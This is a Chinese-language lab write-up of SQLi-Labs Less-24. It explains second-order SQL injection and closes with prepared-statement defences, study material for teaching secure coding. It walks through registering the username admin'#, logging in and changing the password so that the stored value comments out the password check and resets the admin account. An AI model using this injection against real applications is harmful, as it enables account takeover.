# SQLi-Labs Less-24 二次注入 通关笔记

> 前 23 关都是"一次注入"：你输入，SQL 当场执行。
>
> **L24 是"二次注入"：你输入的东西先被存起来，之后在别的地方被拼进 SQL。**
>
> 这一关的目标不是读数据，是**改掉 admin 的密码**。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-24 (Second Degree Injections) |
| 地址 | `http://localhost/sqli-labs/Less-24/` |
| 功能 | 注册 / 登录 / 修改密码 |
| 目标 | 用普通用户身份改掉 `admin` 的密码 |

---

## 二、什么叫"二次注入"

### 2.1 一次注入 vs 二次注入

| | 一次注入 | **二次注入** |
| --- | --- | --- |
| 输入后 | 立刻拼进 SQL 执行 | **先存进数据库** |
| 执行时机 | 当场 | **之后某个功能再用它时** |
| 例子 | `?id=1' union select ...` | 用户名先注册，改密码时才拼进 SQL |

**关键：存储时可能转义了，但"取出来用"的时候没转义。**

### 2.2 这关的两次

**第一次（注册）：**

```php
$username = mysqli_real_escape_string($con1, $_POST['username']);  // 转义了
$sql = "INSERT INTO users (username, password) VALUES ('$username', '$password')";
```

**转义只影响"这一次 INSERT"，存进去的还是原始内容。**

**第二次（改密码）：**

```php
$username = $_SESSION["username"];    // ← 从 session 取，没转义！
$pass     = mysqli_real_escape_string($con1, $_POST['password']);

$sql = "UPDATE users SET PASSWORD='$pass' where username='$username' ...";
```

**这里直接把 session 里的用户名拼进 SQL，没转义。**

---

## 三、我的解题步骤

### 步骤 1：注册一个恶意用户名

**访问 `/new_user.php`，注册：**

```
用户名：admin'#
密码：  123456
确认：  123456
```

**提交后提示注册成功。**

**此时数据库里多了一行：**

```
username = admin'#
password = 123456
```

### 步骤 2：用这个用户登录

**访问 `/login.php`，用 `admin'#` / `123456` 登录。**

**登录成功，跳转到 `logged-in.php`。**

**注意：登录成功后，`$_SESSION['username']` 就等于 `admin'#`。**

### 步骤 3：修改密码

**在修改密码页面填：**

```
当前密码：123456
新密码：  hacked1
确认密码：hacked1
```

**提交后提示：**

```
Password successfully updated
```

### 步骤 4：用 admin 登录验证

**退出，然后用：**

```
admin / hacked1
```

**登录成功，跳到 `logged-in.php`。**

**说明 `admin` 的密码已经被改成 `hacked1` 了。**

---

## 四、原理分析

### 4.1 改密码时的 SQL 长什么样

```php
$sql = "UPDATE users SET PASSWORD='$pass' where username='$username' and password='$curr_pass'";
```

**代入值：**

```
$pass      = "hacked1"
$username  = "admin'#"        ← 来自 session
$curr_pass = "123456"
```

**拼出来：**

```sql
UPDATE users SET PASSWORD='hacked1' where username='admin'#' and password='123456'
                                                       ↑↑
                                                  你的注入
```

**`#'` 把后面的 `and password='123456'` 注释掉了。**

**于是变成：**

```sql
UPDATE users SET PASSWORD='hacked1' where username='admin'
```

**直接改掉了 admin 的密码，根本不需要知道原密码。**

### 4.2 为什么转义"没用"

**看这两处的区别：**

| 步骤 | 处理 | 效果 |
| --- | --- | --- |
| 注册时 | `mysqli_real_escape_string` | 只保证**这次 INSERT** 不报错 |
| 存储 | 原样存 | 数据库里就是 `admin'#` |
| 改密码时 | **从 session 取，没转义** | **直接拼，注入成立** |

**转义是"在拼接的那一刻"才有用的。**

**存的时候转义，用的时候不转义 = 等于没转。**

### 4.3 为什么用 `#` 不用 `-- `

**因为 UPDATE 语句末尾是 `and password='$curr_pass'`，后面还有内容。**

**`#` 能注释到行尾，`-- ` 也行（如果后面有空格）。**

**但 `#` 更稳，不依赖空格。**

---

## 五、二次注入的通用特征

### 5.1 什么样的功能有二次注入

| 特征 | 例子 |
| --- | --- |
| 有"存"和"取"两个环节 | 注册 → 改密码 |
| 存的时候转义了 | INSERT 用了 escape |
| **取的时候没转义** | session 里的值直接拼 |
| 存的内容会进 SQL | 用户名进了 WHERE |

### 5.2 常见场景

| 场景 | 说明 |
| --- | --- |
| 用户名 → 个人中心 | 注册时存，改资料时用 |
| 文章标题 → 编辑页 | 发布时存，编辑时拼 |
| 备注 → 后台查询 | 用户填，后台管理员查 |

---

## 六、踩坑

### 坑 1：注册时用 `admin' -- `

**也能成功，但 `-- ` 需要后面有空格。**

**`#` 更稳。**

### 坑 2：以为注册时就注入了

**注册那个 INSERT 是转义过的，当场不会报错。**

**注入发生在"改密码"那一步。**

### 坑 3：忘了先登录恶意用户

**改密码读的是 `$_SESSION['username']`。**

**你得先以 `admin'#` 登录，session 里才是它。**

### 坑 4：把 admin 密码改乱了

**这关会真的改掉 admin 的密码。**

**做完记得改回来（或者记住新密码）。**

---

## 七、防御

### 7.1 预编译（对二次注入同样有效）

```php
$stmt = $mysqli->prepare("UPDATE users SET password=? WHERE username=? AND password=?");
$stmt->bind_param('sss', $pass, $username, $currPass);
$stmt->execute();
```

**即使 `$username` 是 `admin'#`，也只是一个字符串。**

### 7.2 二次注入的防御重点

| 环节 | 做法 |
| --- | --- |
| **存入时** | 校验/白名单（用户名只允许字母数字） |
| **取出时** | **照样要参数化**——不要假设"库里的是干净的" |
| 关键操作 | 加二次校验（改密码要验证原密码） |

### 7.3 最关键的一条

> **"数据来自数据库"不代表"数据是安全的"。**
>
> **二次注入就是利用了这种信任。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 类型 | **二次注入** |
| 第一次 | 注册用户名 `admin'#`（存进库） |
| 第二次 | 改密码时，session 里的用户名拼进 UPDATE |
| 结果 | **admin 密码被改** |
| 关键 | 存的时候转义了，用的时候没转义 |

**一句话**：

> **一次注入在"输入"时发生，二次注入在"使用"时发生。**
>
> **中间隔了一个数据库，所以转义被"绕过"了。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: Second Order SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
